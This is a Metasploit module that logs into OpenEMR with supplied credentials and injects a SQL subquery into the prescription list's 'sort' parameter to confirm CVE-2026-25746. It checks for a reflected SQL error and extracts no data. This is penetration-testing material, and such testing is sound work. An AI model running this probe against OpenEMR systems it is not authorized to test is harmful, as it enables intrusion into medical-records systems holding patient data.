##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Authenticated SQL Injection in Prescription List sort',
        'Description' => %q{
          Authenticated SQL injection (CWE-89) in OpenEMR prior to 8.0.0.
          C_Prescription::list_action (Prescription::prescriptions_factory) concatenates the
          GET 'sort' parameter into an ORDER BY clause without sanitization, reachable at
          /controller.php?prescription=&list=&id=<pid>&sort=<inj>. An authenticated user with
          the patients/rx ACL can inject SQL (error/boolean/time based). This module confirms
          the vulnerability read-only via a reflected SQL error referencing a non-existent
          table name injected into the sort parameter.
        },
        'Author' => [
          'ChrisSub08', # original PoC author
          'Rezwanul Haque', # module author
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25746']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptInt.new('PID', [true, 'Patient ID whose prescription list to target', 1])
      ]
    )
  end

  # Unique non-existent table name injected into the sort parameter. When reflected
  # inside the SQL error it proves the injection reached the ORDER BY clause.
  MARKER = 'amndr_no_such_tbl_x7'.freeze

  def fail_marker?(body)
    return true if body.nil?

    body.include?('Site ID is missing') ||
      body.include?('login_screen.php') ||
      body.include?('session timeout') ||
      body.downcase.include?('authentication')
  end

  # Phase 0: seed a PHP session by hitting the login screen.
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return nil unless res

    res.get_cookies
  end

  # Phase 1: POST the login. On success OpenEMR 302s to main.php?token_main=...
  def authenticate(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to login request')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP code #{res.code} during login")
      return nil
    end

    location = res.headers['Location'].to_s

    if location.include?('login_screen.php') || location.include?('error=1') ||
       res.body.to_s.include?('login_screen.php')
      print_error('Login failed - check USERNAME/PASSWORD/SITE')
      return nil
    end

    # refresh the session id (it rotates after login)
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    unless location.include?('token_main')
      print_error('Login did not redirect to main.php?token_main (two-phase login not satisfied)')
      return nil
    end

    [cookies, location]
  end

  # Phase 2: finalize the session by fetching the token_main redirect target.
  def finalize_session(cookies, location)
    uri =
      if location.start_with?('http')
        location
      else
        normalize_uri(target_uri.path, 'interface', 'main', location.sub(%r{^/?interface/main/}, ''))
      end

    # Rebuild robustly: strip any leading path, keep query, route under interface/main
    query = location.include?('?') ? location.split('?', 2).last : ''

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main.php'),
      'cookie' => cookies,
      'vars_get' => parse_query(query)
    )

    unless res
      print_error('No response finalizing session')
      return nil
    end

    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?
    cookies
  end

  def parse_query(query)
    vars = {}
    query.to_s.split('&').each do |pair|
      k, v = pair.split('=', 2)
      next if k.nil? || k.empty?

      vars[k] = v.to_s
    end
    vars
  end

  def run
    cookies = seed_session
    if cookies.nil?
      print_error('Failed to seed PHP session from login_screen.php')
      return
    end

    auth = authenticate(cookies)
    return if auth.nil?

    cookies, location = auth

    cookies = finalize_session(cookies, location)
    return if cookies.nil?

    print_status('Authenticated and session finalized; sending SQL injection probe')

    injection = "(SELECT 1 FROM #{MARKER})"

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'controller.php'),
      'cookie' => cookies,
      'vars_get' => {
        'prescription' => '',
        'list' => '',
        'id' => datastore['PID'].to_s,
        'sort' => injection,
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response to injection request')
      return
    end

    body = res.body.to_s

    if fail_marker?(body)
      print_error('Response indicates session/auth failure or missing site context (not real evidence)')
      return
    end

    unless body.include?('SQL Statement failed') && body.include?(MARKER)
      print_error('No reflected SQL error referencing the injected marker - target not vulnerable or not reachable')
      return
    end

    print_good('SQL injection confirmed in Prescription list sort parameter (CVE-2026-25746)')
    print_good("Reflected SQL error references injected marker table '#{MARKER}':")

    snippet = body[/.{0,120}#{Regexp.escape(MARKER)}.{0,120}/m]
    print_line(snippet.strip) if snippet

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Authenticated SQL Injection (Prescription sort)',
      refs: references,
      info: "Reflected SQL error referencing injected marker #{MARKER}"
    )
  end
end